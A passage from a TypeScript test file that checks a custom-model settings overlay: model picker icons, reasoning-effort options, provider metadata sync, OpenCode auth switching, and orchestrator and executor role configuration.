    trigger.setAttribute('data-model-label', 'Gemini 4 Neon');
    trigger.querySelector('span.whitespace-nowrap')!.textContent = 'Gemini 4 Neon';
    await vi.waitFor(() => {
      expect(trigger.querySelector('.agy-custom-model-icon.agy-trigger-icon')).toBeNull();
    });

    // Picker dropdown mounts custom logo on custom rows (including inside empty leading slot) and never on native rows
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center">
        <span class="shrink-0 w-4"><svg class="native-gemini" width="14" height="14" viewBox="0 0 24 24"><path d="M12 2Z"></path></svg></span>
        <span>Gemini 4 Neon</span>
      </div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-astra">
        <span class="shrink-0 w-4"></span>
        <span>Codex 6.2 Astra</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(() => {
      const customRow = menu.querySelector<HTMLElement>('[data-model="models/codex-astra"]')!;
      const iconInSlot = customRow.querySelector(':scope > span.shrink-0.w-4 > .agy-custom-model-icon svg');
      expect(iconInSlot).toBeTruthy();
      expect(iconInSlot?.querySelectorAll('circle').length).toBe(5);
    });
    expect(menu.querySelectorAll('.agy-custom-model-icon').length).toBe(1);

    // Closing the menu removes injected custom icon cleanly
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => {
      expect(menu.querySelector('.agy-custom-model-icon')).toBeNull();
    });
  });

  it('keeps local overlay Adaptive Anthropic and No-Think patterns in parity with @custgrav/kernel', () => {
    const typesMod = overlayTypes as {
      ADAPTIVE_ANTHROPIC_PATTERN?: RegExp;
      NO_THINK_PREFIX_PATTERN?: RegExp;
    };
    expect(typesMod.ADAPTIVE_ANTHROPIC_PATTERN).toBeInstanceOf(RegExp);
    expect(typesMod.NO_THINK_PREFIX_PATTERN).toBeInstanceOf(RegExp);
    expect(typesMod.ADAPTIVE_ANTHROPIC_PATTERN!.source).toBe(KERNEL_ADAPTIVE_ANTHROPIC_PATTERN.source);
    expect(typesMod.ADAPTIVE_ANTHROPIC_PATTERN!.flags).toBe(KERNEL_ADAPTIVE_ANTHROPIC_PATTERN.flags);
    expect(typesMod.NO_THINK_PREFIX_PATTERN!.source).toBe(KERNEL_NO_THINK_PREFIX_PATTERN.source);
    expect(typesMod.NO_THINK_PREFIX_PATTERN!.flags).toBe(KERNEL_NO_THINK_PREFIX_PATTERN.flags);
  });

  it('enforces no-think hiding, Adaptive Anthropic collapsed UI efforts, effectiveReasoningEfforts cache/stripping, and provider presets pass-through', async () => {
    const models = [
      {
        ...model,
        name: 'models/adaptive-claude',
        displayName: 'Adaptive Claude',
        provider: 'anthropic',
        apiFormat: 'anthropic',
        externalModelName: 'claude-sonnet-4-6',
        reasoningEffort: 'max',
      },
      {
        ...model,
        name: 'models/no-think-prefix',
        displayName: 'No Think Prefixed',
        provider: 'anthropic',
        apiFormat: 'anthropic',
        externalModelName: 'no-think/claude-sonnet-4-6',
      },
      {
        ...model,
        name: 'models/gemini-3-pro',
        displayName: 'Gemini 3 Pro',
        provider: 'google',
        apiFormat: 'google',
        externalModelName: 'gemini-3-pro-preview',
        effectiveReasoningEfforts: ['low', 'high'],
        reasoningEffort: 'low',
      },
      {
        ...model,
        name: 'models/preset-responses',
        displayName: 'Preset Responses',
        provider: 'custom-resp-preset',
        externalModelName: 'gpt-5',
        reasoningEffort: 'high',
      },
    ];
    const extendedPresets = [
      ...presets,
      {
        id: 'custom-resp-preset',
        label: 'Custom Responses',
        defaultUrl: 'https://provider.example/v1/responses',
        apiFormat: 'openai-responses',
        keyRequired: true,
      },
    ];
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="No Think Prefixed">
         <span>No Think Prefixed</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      models,
      undefined,
      ({ setHandler }) => {
        setHandler('storage:get-provider-presets', () => extendedPresets);
      },
    );
    await settle();

    // No-think prefix hides trigger effort span
    expect(f.document.querySelector('[data-testid="model-selector-trigger"] .agy-trigger-effort')).toBeNull();

    // Picker cache retains effectiveReasoningEfforts
    const cached = JSON.parse(f.dom.window.sessionStorage.getItem('agy_custom_models_picker_cache_v1') || '[]') as {
      name: string;
      effectiveReasoningEfforts?: string[];
    }[];
    expect(cached.find((m) => m.name === 'models/gemini-3-pro')?.effectiveReasoningEfforts).toEqual(['low', 'high']);

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" data-model="models/adaptive-claude"><span>Adaptive Claude</span></div>
      <div role="menuitem" data-model="models/no-think-prefix"><span>No Think Prefixed</span></div>
      <div role="menuitem" data-model="models/gemini-3-pro"><span>Gemini 3 Pro</span></div>
      <div role="menuitem" data-model="models/preset-responses"><span>Preset Responses</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(() => {
      expect(menu.querySelector('[data-model="models/adaptive-claude"] .agy-reasoning-control')).toBeTruthy();
      expect(menu.querySelector('[data-model="models/gemini-3-pro"] .agy-reasoning-control')).toBeTruthy();
      expect(menu.querySelector('[data-model="models/preset-responses"] .agy-reasoning-control')).toBeTruthy();
    });
    expect(menu.querySelector('[data-model="models/no-think-prefix"] .agy-reasoning-control')).toBeNull();

    // Adaptive Anthropic drops minimal & xhigh
    let panel = (await hoverPickerRow(
      f.dom,
      menu.querySelector<HTMLElement>('[data-model="models/adaptive-claude"]')!,
    ))!;
    expect(
      [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].map((b) => b.dataset.effort),
    ).toEqual(['', 'none', 'low', 'medium', 'high', 'max']);

    // effectiveReasoningEfforts drives dropdown choices
    panel = (await hoverPickerRow(f.dom, menu.querySelector<HTMLElement>('[data-model="models/gemini-3-pro"]')!))!;
    expect(
      [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].map((b) => b.dataset.effort),
    ).toEqual(['', 'low', 'high']);

    // Opening Edit on gemini-3-pro keeps wire-derived effectiveReasoningEfforts in BOTH selects until target changes
    const geminiRow = f.document.querySelector<HTMLElement>('[data-model-name="models/gemini-3-pro"]')!;
    await f.click('Edit', geminiRow);
    const editDefaultSelect = f.input('agy-default-reasoning-effort') as unknown as HTMLSelectElement;
    const editEffortSelect = f.input('agy-reasoning-effort') as unknown as HTMLSelectElement;
    expect([...editDefaultSelect.options].map((o) => o.value)).toEqual(['', 'low', 'high']);
    expect([...editEffortSelect.options].map((o) => o.value)).toEqual(['', 'low', 'high']);
    await f.click('Save model');
    const savedGemini = f.getModels().find((entry) => entry.name === 'models/gemini-3-pro')!;
    expect(savedGemini).not.toHaveProperty('effectiveReasoningEfforts');
  });

  it('syncs reasoning metadata via Sync from provider and updates nativeRoles Mendel hint in Edit/Add modal', async () => {
    const f = await fixture(undefined, [model]);
    f.handlers['storage:refresh-model-metadata'] = () => ({
      success: true,
      found: true,
      modelName: model.name,
      externalModelName: 'model-a',
      supportsThinking: true,
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh'],
      defaultReasoningEffort: 'medium',
    });

    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.document.getElementById('agy-modal-card')!.textContent).toContain('AICode Mendel');
    expect(f.document.getElementById('agy-modal-card')!.textContent).toContain('AICODE_ENDPOINT_URL');
    await f.click('Sync from provider', f.document.getElementById('agy-modal-card')!);
    expect(f.invoke).toHaveBeenCalledWith('storage:refresh-model-metadata', model.name, 'model-a');
    expect(f.input('agy-supports-thinking').value).toBe('true');
    expect(f.input('agy-default-reasoning-effort').value).toBe('medium');
    expect(
      [...f.document.querySelectorAll<HTMLInputElement>('#agy-supported-reasoning-efforts input:checked')].map(
        (i) => i.value,
      ),
    ).toEqual(['low', 'medium', 'high', 'xhigh']);
    await f.click('Close');

    // When adding a new model, Sync from provider falls back to storage:discover-models
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [
        {
          id: 'new-reasoning-model',
          supportsThinking: true,
          supportedReasoningEfforts: ['none', 'low', 'high'],
          defaultReasoningEffort: 'low',
        },
      ],
    });
    await f.click('Add model');
    f.input('agy-api-key', 'sk-sync-test');
    f.input('agy-model-id', 'new-reasoning-model');
    await f.click('Sync from provider', f.document.getElementById('agy-modal-card')!);
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:discover-models',
      expect.objectContaining({ externalModelName: 'new-reasoning-model' }),
    );
    expect(
      [...f.document.querySelectorAll<HTMLInputElement>('#agy-supported-reasoning-efforts input:checked')].map(
        (i) => i.value,
      ),
    ).toEqual(['none', 'low', 'high']);
    expect(f.input('agy-default-reasoning-effort').value).toBe('low');
  });

  it('opens Roles & Swarm modal without requireSuccess failure, edits/saves/resets config, and renders Mendel diagnostics row', async () => {
    const f = await fixture();
    let storedConfig: Record<string, unknown> = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
      pinned: { orchestrators: ['MODEL_PIN_1'] },
    };
    const defaultConfig = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    };
    // Intentionally omit `success: true` on getter to match model-actions RPC contract
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: storedConfig,
      defaults: defaultConfig,
      effectiveRoles: { orchestrators: ['MODEL_PIN_1'], executors: [] },
      configSource: 'file',
    });
    f.handlers['storage:save-orchestrator-roles-config'] = (next) => {
      storedConfig = next as Record<string, unknown>;
      return {
        success: true,
        config: storedConfig,
        defaults: defaultConfig,
        effectiveRoles: { orchestrators: ['MODEL_CUSTOM_A'], executors: ['MODEL_CUSTOM_B'] },
        configSource: 'file',
      };
    };
    f.handlers['storage:reset-orchestrator-roles-config'] = () => {
      storedConfig = defaultConfig;
      return {
        success: true,
        config: storedConfig,
        defaults: defaultConfig,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'default',
      };
    };

    await f.click('Roles & Swarm');
    expect(f.invoke).toHaveBeenCalledWith('storage:get-orchestrator-roles-config');
    const modalCard = f.document.getElementById('agy-modal-card')!;
    expect(f.document.getElementById('agy-modal-title')?.textContent).toBe('Roles & Swarm');
    const legacyOrchBtn = modalCard.querySelector<HTMLButtonElement>(
      '#agy-roles-models-list [data-model-name="models/primary"] button[data-role-action="orchestrator"]',
    );
    expect(legacyOrchBtn?.disabled).toBe(true);
    expect(legacyOrchBtn?.getAttribute('aria-pressed')).toBe('false');
    expect(f.input('agy-orch-pinned-orch').value).toContain('MODEL_PIN_1');
    expect((f.document.getElementById('agy-orch-preview') as HTMLElement).textContent).toContain('MODEL_PIN_1');
    const swarmSelect = f.document.getElementById('agy-orch-swarm-default-model') as HTMLSelectElement;
    const swarmModeGroup = f.document.getElementById('agy-orch-swarm-mode') as HTMLElement;
    expect(swarmModeGroup?.getAttribute('role')).toBe('radiogroup');
    const swarmOffRadio = swarmModeGroup.querySelector<HTMLButtonElement>('[data-swarm-mode="off"]')!;
    const swarmAllRadio = swarmModeGroup.querySelector<HTMLButtonElement>('[data-swarm-mode="all"]')!;
    expect(swarmSelect.value).toBe('');
    expect(swarmSelect.options[0]?.textContent).toBe('Inherit coordinator (off)');
    expect(swarmOffRadio.getAttribute('aria-checked')).toBe('true');
    expect(modalCard.textContent).toContain('native role pickers only');

    const pickedSwarmModel = swarmSelect.options[1]?.value || 'models/swarm-opt';
    if (!swarmSelect.options[1]) {
      const opt = f.document.createElement('option');
      opt.value = pickedSwarmModel;
      opt.textContent = pickedSwarmModel;
      swarmSelect.append(opt);
    }
    f.input('agy-orch-mode', 'replace');
    f.input('agy-orch-placement', 'prepend');
    f.input('agy-orch-role-id-mode', 'both');
    f.input('agy-orch-filter', 'false');
    f.input('agy-orch-swarm-default-model', pickedSwarmModel);
    await f.click('All enabled', swarmModeGroup);
    f.input('agy-orch-pinned-orch', 'MODEL_CUSTOM_A');
    f.input('agy-orch-exclude-exec', 'MODEL_DROP_1');
    await f.click('Save', modalCard);
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-orchestrator-roles-config',
      expect.objectContaining({
        schemaVersion: 1,
        mode: 'replace',
        customPlacement: 'prepend',
        roleIdMode: 'both',
        filterByUpstreamCatalog: false,
        swarmDefaultWorkerModel: pickedSwarmModel,
        includeCustomInSwarmSuggestedModels: true,
        pinned: { orchestrators: ['MODEL_CUSTOM_A'] },
        exclude: { executors: ['MODEL_DROP_1'] },
      }),
    );
    expect((f.document.getElementById('agy-orch-preview') as HTMLElement).textContent).toContain('MODEL_CUSTOM_A');

    await f.click('Reset defaults', modalCard);
    expect(f.invoke).not.toHaveBeenCalledWith('storage:reset-orchestrator-roles-config');
    await f.click('Reset defaults', f.document.querySelector('.agy-modal-stacked')!);
    expect(f.invoke).toHaveBeenCalledWith('storage:reset-orchestrator-roles-config');
    expect(f.input('agy-orch-mode').value).toBe('merge');
    expect(swarmSelect.value).toBe('');
    expect(swarmOffRadio.getAttribute('aria-checked')).toBe('true');
    expect(swarmAllRadio.getAttribute('aria-checked')).toBe('false');
    await f.click('Close', modalCard);

    f.handlers['storage:get-diagnostics'] = () => ({
      success: true,
      active: 0,
      capacity: 200,
      summary: { requests: 1, succeeded: 1, failed: 0, cancelled: 0, measuredRequests: 0 },
      recentModels: ['models/primary'],
      requests: [],
      orchestratorRoles: {
        aicodeMendelActive: true,
        aicodeFetchConfigSeen: true,
        seedDrift: true,
        orchestratorCount: 3,
        executorCount: 2,
        counters: { cloudCodeMerged: 1, aicodeMerged: 4, synthesized: 2, seedDrift: 1, parseWarnings: 0, unchanged: 0 },
      },
    });
    await f.click('Diagnostics');
    const summaryText = f.document.getElementById('agy-diagnostics-summary')!.textContent || '';
    expect(summaryText).toContain('Orchestrator roles / Mendel');
    expect(summaryText).toContain('AICode Mendel');
    expect(summaryText).toContain(':fetchConfig seen: yes');
    expect(summaryText).toContain('seedDrift: detected');
    expect(summaryText).toContain('3 orchestrators');
    expect(summaryText).toContain('2 executors');
    expect(summaryText).toContain('ccpa=1, aicode=4');
  });

  it('preserves Edit effectiveReasoningEfforts until target/sync changes, validates draft sync connection changes, supports non-standard default sync, and handles per-role nativeSeeds toggles', async () => {
    // 1. Edit Sync invalidation of effectiveReasoningEfforts + non-standard default 'ultra' without explicit list
    const geminiEffortsModel = {
      ...model,
      name: 'models/gemini-efforts',
      displayName: 'Gemini Efforts',
      provider: 'google',
      apiFormat: 'google',
      externalModelName: 'gemini-3-pro-preview',
      effectiveReasoningEfforts: ['low', 'high'],
      reasoningEffort: 'low',
    };
    const f = await fixture(undefined, [geminiEffortsModel]);
    f.handlers['storage:refresh-model-metadata'] = () => ({
      success: true,
      found: true,
      modelName: geminiEffortsModel.name,
      externalModelName: 'gemini-3-pro-preview',
      supportsThinking: true,
      defaultReasoningEffort: 'ultra',
    });

    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(
      [...(f.input('agy-default-reasoning-effort') as unknown as HTMLSelectElement).options].map((o) => o.value),
    ).toEqual(['', 'low', 'high']);
    expect([...(f.input('agy-reasoning-effort') as unknown as HTMLSelectElement).options].map((o) => o.value)).toEqual([
      '',
      'low',
      'high',
    ]);

    await f.click('Sync from provider', f.document.getElementById('agy-modal-card')!);
    expect(f.input('agy-default-reasoning-effort').value).toBe('ultra');
    expect(
      [...(f.input('agy-default-reasoning-effort') as unknown as HTMLSelectElement).options].map((o) => o.value),
    ).not.toEqual(['', 'low', 'high']);
    await f.click('Close');

    // Sync contradictions: supportedReasoningEfforts=['low','high'] + defaultReasoningEffort='medium' ignores contradictory default
    f.handlers['storage:refresh-model-metadata'] = () => ({
      success: true,
      found: true,
      modelName: geminiEffortsModel.name,
      externalModelName: 'gemini-3-pro-preview',
      supportsThinking: true,
      supportedReasoningEfforts: ['low', 'high'],
      defaultReasoningEffort: 'medium',
    });
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    await f.click('Sync from provider', f.document.getElementById('agy-modal-card')!);
    expect(f.input('agy-default-reasoning-effort').value).toBe('');
    await f.click('Close');

    // 2. Edit Sync tight connection parity: changing apiFormat or customHeaders routes to discoverModels instead of stale refreshModelMetadata
    const f2 = await fixture(undefined, [
      { ...model, name: 'models/format-switch', customHeaders: { 'X-Workspace': '********' } },
    ]);
    const refreshSpy = vi.fn(() => ({ success: true, found: true }));
    f2.handlers['storage:refresh-model-metadata'] = refreshSpy;
    f2.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [{ id: 'model-a', supportsThinking: true, supportedReasoningEfforts: ['low', 'high'] }],
    });

    await f2.click('Edit', f2.document.getElementById('agy-custom-models-content')!);
    f2.input('agy-api-format', 'anthropic');
    await f2.click('Sync from provider', f2.document.getElementById('agy-modal-card')!);
    expect(refreshSpy).not.toHaveBeenCalled();
    expect(f2.invoke).toHaveBeenCalledWith(
      'storage:discover-models',
      expect.objectContaining({ apiFormat: 'anthropic' }),
    );

    // Changing apiUrl while keeping masked apiKey refuses stale refresh and asks for fresh credentials
    f2.input('agy-api-url', 'https://other.example/v2/messages');
    await f2.click('Sync from provider', f2.document.getElementById('agy-modal-card')!);
    expect(refreshSpy).not.toHaveBeenCalled();
    expect(f2.document.querySelector('#agy-modal-card > .agy-status')?.textContent).toMatch(
      /fresh credentials|API key/i,
    );
    await f2.click('Close');

    // 3. Per-role nativeSeeds toggles in Orchestrator roles modal (single-role override must NOT emit executors: [])
    const savedConfigs: Record<string, unknown>[] = [];
    const defaultCfg = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    };
    let currentCfg: Record<string, unknown> = {
      ...defaultCfg,
      nativeSeeds: { orchestrators: ['a'] },
    };
    f2.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: currentCfg,
      defaults: defaultCfg,
      effectiveRoles: { orchestrators: ['a'], executors: ['seed-exec'] },
      configSource: 'file',
    });
    f2.handlers['storage:save-orchestrator-roles-config'] = (cfg) => {
      savedConfigs.push(cfg as Record<string, unknown>);
      currentCfg = cfg as Record<string, unknown>;
      return {
        success: true,
        config: currentCfg,
        defaults: defaultCfg,
        effectiveRoles: { orchestrators: ['a'], executors: [] },
        configSource: 'file',
      };
    };

    await f2.click('Roles & Swarm');
    const modalCard = f2.document.getElementById('agy-modal-card')!;
    const orchOverride = f2.input('agy-orch-override-seeds-orch');
    const execOverride = f2.input('agy-orch-override-seeds-exec');
    expect(orchOverride.checked).toBe(true);
    expect(execOverride.checked).toBe(false);

    // Save immediately without modifying seeds -> executors remains omitted (undefined), NOT []
    await f2.click('Save', modalCard);
    expect(savedConfigs[0].nativeSeeds).toEqual({ orchestrators: ['a'] });

    // Enable empty executors override explicitly -> preserves orchestrators and emits executors: []
    execOverride.checked = true;
    await f2.click('Save', modalCard);
    expect(savedConfigs[1].nativeSeeds).toEqual({ orchestrators: ['a'], executors: [] });

    // Clear both overrides and textareas -> omits nativeSeeds completely
    orchOverride.checked = false;
    execOverride.checked = false;
    f2.input('agy-orch-seeds-orch', '');
    f2.input('agy-orch-seeds-exec', '');
    await f2.click('Save', modalCard);
    expect(savedConfigs[2]).not.toHaveProperty('nativeSeeds');
  });

  it('routes OpenCode auth mode switches to matching draft discovery/validation and ignores stale async Sync responses', async () => {
    const withOpencodePreset = (ctx: {
      setHandler: (channel: string, fn: (...args: unknown[]) => unknown) => void;
    }) => {
      ctx.setHandler('storage:get-provider-presets', () => [
        ...presets,
        {
          id: 'opencode',
          label: 'OpenCode Zen',
          defaultUrl: 'https://opencode.ai/zen/v1',
          apiFormat: 'openai',
          keyRequired: false,
        },
      ]);
    };

    // 1a. OpenCode saved API key -> switch to Keyless request -> Sync calls discoverModels with apiKey:'none' (NOT saved refresh)
    const opencodeKeyed = {
      name: 'models/opencode-keyed',
      displayName: 'OpenCode Keyed',
      provider: 'opencode',
      apiFormat: 'openai',
      apiUrl: 'https://opencode.ai/zen/v1',
      apiKey: '********',
      externalModelName: 'zen-pro',
      enabled: true,
    };
    const f1 = await fixture(undefined, [opencodeKeyed], undefined, withOpencodePreset);
    const refreshSpy1 = vi.fn(() => ({ success: true, found: true }));
    f1.handlers['storage:refresh-model-metadata'] = refreshSpy1;
    f1.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [{ id: 'zen-pro', supportsThinking: true, supportedReasoningEfforts: ['low', 'high'] }],
    });

    await f1.click('Edit', f1.document.getElementById('agy-custom-models-content')!);
    f1.input('agy-opencode-auth', 'noAuth');
    await f1.click('Sync from provider', f1.document.getElementById('agy-modal-card')!);
    expect(refreshSpy1).not.toHaveBeenCalled();
    expect(f1.invoke).toHaveBeenCalledWith(
      'storage:discover-models',
      expect.objectContaining({ provider: 'opencode', apiKey: 'none' }),
    );
    await f1.click('Close');

    // 1b. OpenCode saved keyless ('none') -> switch to API key with blank input -> Sync fails with credential error
    const opencodeKeyless = {
      ...opencodeKeyed,
      name: 'models/opencode-keyless',
      apiKey: 'none',
    };
    const f2 = await fixture(undefined, [opencodeKeyless], undefined, withOpencodePreset);
    const refreshSpy2 = vi.fn(() => ({ success: true, found: true }));
    const discoverSpy2 = vi.fn(() => ({ success: true, models: [] }));
    f2.handlers['storage:refresh-model-metadata'] = refreshSpy2;
    f2.handlers['storage:discover-models'] = discoverSpy2;

    await f2.click('Edit', f2.document.getElementById('agy-custom-models-content')!);
    f2.input('agy-opencode-auth', 'auth');
    await f2.click('Sync from provider', f2.document.getElementById('agy-modal-card')!);
    expect(refreshSpy2).not.toHaveBeenCalled();
    expect(discoverSpy2).not.toHaveBeenCalled();
    expect(f2.document.querySelector('#agy-modal-card > .agy-status')?.textContent).toMatch(/API key/i);
    await f2.click('Close');

    // 2. Deferred async Sync response must NOT overwrite fields after target modelId changes mid-flight
    const editable = {
      ...model,
      name: 'models/async-race',
      externalModelName: 'model-a',
      supportsVision: false,
      contextWindow: 32000,
    };
    const f3 = await fixture(undefined, [editable]);
    let resolveDeferred!: (value: unknown) => void;
    f3.handlers['storage:refresh-model-metadata'] = () =>
      new Promise((resolve) => {
        resolveDeferred = resolve;
      });

    await f3.click('Edit', f3.document.getElementById('agy-custom-models-content')!);
    const modal = f3.document.getElementById('agy-modal-card')!;
    const syncBtn = Array.from(modal.querySelectorAll('button')).find(
      (btn) => btn.textContent?.trim() === 'Sync from provider',
    )!;
    syncBtn.click();
    await settle();

    // Mutate target while IPC is in flight
    f3.input('agy-model-id', 'model-b');
    f3.input('agy-vision', 'false');
    resolveDeferred({
      success: true,
      found: true,
      modelName: editable.name,
      externalModelName: 'model-a',
      supportsThinking: true,
      supportsVision: true,
      supportedReasoningEfforts: ['high'],
      defaultReasoningEffort: 'high',
      maxOutputTokens: 64000,
    });
    await settle();

    expect(f3.input('agy-model-id').value).toBe('model-b');
    expect(f3.input('agy-vision').value).toBe('false');
    expect((f3.input('agy-supported-effort-high') as HTMLInputElement).checked).toBe(false);
    expect(f3.input('agy-default-reasoning-effort').value).toBe('');
    expect(f3.input('agy-max-output').value).toBe('');
    expect(f3.document.querySelector('#agy-modal-card > .agy-status')?.textContent).not.toMatch(
      /Synced metadata for model-a/,
    );
  });

  it('provides header quick Restart, inline Discover-local empty status, 1-click role toggles, and inline Sync', async () => {
    const f = await fixture(undefined, [
      {
        ...model,
        name: 'models/row-sync',
        displayName: 'Row Sync',
        reasoningEffort: 'low',
        supportedReasoningEfforts: ['low', 'high'],
        nativeRoles: ['orchestrator'],
      },
    ]);
    const restartBtn = f.document.getElementById('agy-restart-runtime') as HTMLButtonElement;
    expect(restartBtn).toBeTruthy();
    expect(restartBtn.dataset.agyTooltip).toContain('Relaunch Antigravity');

    const configSwitch = f.document.getElementById('agy-toggle-config') as HTMLButtonElement;
    configSwitch.click();
    await settle();
    expect(restartBtn.hidden).toBe(false);
    restartBtn.click();
    await settle();
    await f.click('Cancel');
    expect(f.invoke).not.toHaveBeenCalledWith('storage:restart-runtime');
    restartBtn.click();
    await settle();
    await f.click('Restart now');
    expect(f.invoke).toHaveBeenCalledWith('storage:restart-runtime');
    expect(f.document.getElementById('agy-main-status')?.textContent).toContain(
      'Proxy runtime and model catalog reloaded.',
    );

    configSwitch.click();
    await settle();

    // 2. Discover local with no running servers reports inline status without opening an unnecessary modal
    f.handlers['storage:discover-local'] = () => ({ success: true, servers: [] });
    await f.click('Discover local');
    expect(f.document.getElementById('agy-modal-card')).toBeNull();
    expect(f.document.getElementById('agy-main-status')?.textContent).toContain('No local model servers were found');

    // 3. Inline 1-click Orchestrator / Executor toggles mutate nativeRoles cleanly without opening Edit modal
    const row = () =>
      f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/row-sync"]')!;
    const orchBtn = () =>
      Array.from(row().querySelectorAll<HTMLButtonElement>('button')).find((b) => b.textContent === 'Orchestrator')!;
    const execBtn = () =>
      Array.from(row().querySelectorAll<HTMLButtonElement>('button')).find((b) => b.textContent === 'Executor')!;
    expect(orchBtn().getAttribute('aria-pressed')).toBe('true');
    expect(execBtn().getAttribute('aria-pressed')).toBe('false');

    execBtn().click();
    await settle();
    expect(f.getModels()[0].nativeRoles).toEqual(['orchestrator', 'executor']);
    expect(execBtn().getAttribute('aria-pressed')).toBe('true');
    expect(execBtn().classList.contains('agy-btn-role-on')).toBe(true);

    orchBtn().click();
    await settle();
    expect(f.getModels()[0].nativeRoles).toEqual(['executor']);

    execBtn().click();
    await settle();
    expect(f.getModels()[0].nativeRoles).toBeUndefined();

    // 4. Inline 1-click Sync refreshes metadata and clears stale reasoningEffort not present in synced list
    f.handlers['storage:refresh-model-metadata'] = () => ({
      success: true,
      found: true,
      modelName: 'models/row-sync',
      externalModelName: 'model-a',
      supportsThinking: true,
      supportedReasoningEfforts: ['medium', 'high'],
      defaultReasoningEffort: 'high',
      supportsVision: true,
      contextWindow: 128000,
      maxOutputTokens: 16384,
    });
    const syncRowBtn = Array.from(row().querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Sync',
    )!;
    syncRowBtn.click();
    await settle();
    expect(f.invoke).toHaveBeenCalledWith('storage:refresh-model-metadata', 'models/row-sync', undefined);
    expect(f.getModels()[0]).toMatchObject({
      supportsThinking: true,
      supportedReasoningEfforts: ['medium', 'high'],
      defaultReasoningEffort: 'high',
      supportsVision: true,
      contextWindow: 128000,
      maxOutputTokens: 16384,
    });
    expect(f.getModels()[0].reasoningEffort).toBeUndefined();
    expect(row().querySelector('.agy-status')?.textContent).toContain('Synced metadata for model-a');

    // 5. Inline Sync ignores late responses if the model is deleted in-flight & Restart supports app-relaunch
    let resolveLateSync!: (value: unknown) => void;
    f.handlers['storage:refresh-model-metadata'] = () =>
      new Promise((resolve) => {
        resolveLateSync = resolve;
      });
    const saveCallsBeforeLate = f.invoke.mock.calls.filter(([c]) => c === 'storage:save-custom-model').length;
    const syncAgainBtn = Array.from(row().querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Sync',
    )!;
    syncAgainBtn.click();
    await settle();

    // Remove the model before Sync resolves
    await f.click('Delete', row());
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    resolveLateSync({ success: true, found: true, supportsThinking: false });
    await settle();
    expect(f.getModels()).toHaveLength(0);
    expect(f.invoke.mock.calls.filter(([c]) => c === 'storage:save-custom-model')).toHaveLength(saveCallsBeforeLate);

    // Header Restart displays app-relaunch status without calling storage:get-custom-models again
    f.handlers['storage:restart-runtime'] = () => ({
      success: true,
      mode: 'app-relaunch',
      message: 'Restarting Antigravity…',
    });
    const getCallsBeforeRelaunch = f.invoke.mock.calls.filter(([c]) => c === 'storage:get-custom-models').length;
    restartBtn.click();
    await settle();
    await f.click('Restart now');
    expect(restartBtn.disabled).toBe(true);
    expect(restartBtn.textContent).toBe('Restarting…');
    expect(f.document.getElementById('agy-main-status')?.textContent).toBe('Restarting Antigravity…');
    expect(f.invoke.mock.calls.filter(([c]) => c === 'storage:get-custom-models')).toHaveLength(getCallsBeforeRelaunch);
  });

  it('decorates the Orchestrator submenu with custom icons, effort labels, and Thinking effort panel synced with primary menu and triggers', async () => {
    const astraModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'],
      nativeRoles: ['orchestrator', 'executor'],
    };
    const solModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-sol',
      displayName: 'Codex 6.2 Sol',
      externalModelName: 'gpt-6.2-sol',
      reasoningEffort: 'medium',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'],
      nativeRoles: ['orchestrator', 'executor'],
    };
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" aria-expanded="true" aria-controls="main-model-menu">
         <span class="whitespace-nowrap">Orchestrator <span class="text-muted-foreground">Codex 6.2 Astra</span></span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [astraModel, solModel],
    );
    await settle();

    // Composite Orchestrator composer trigger displays effort badge without a bogus icon before "Orchestrator"
    const composerTrigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    await vi.waitFor(() => {
      expect(composerTrigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' Low');
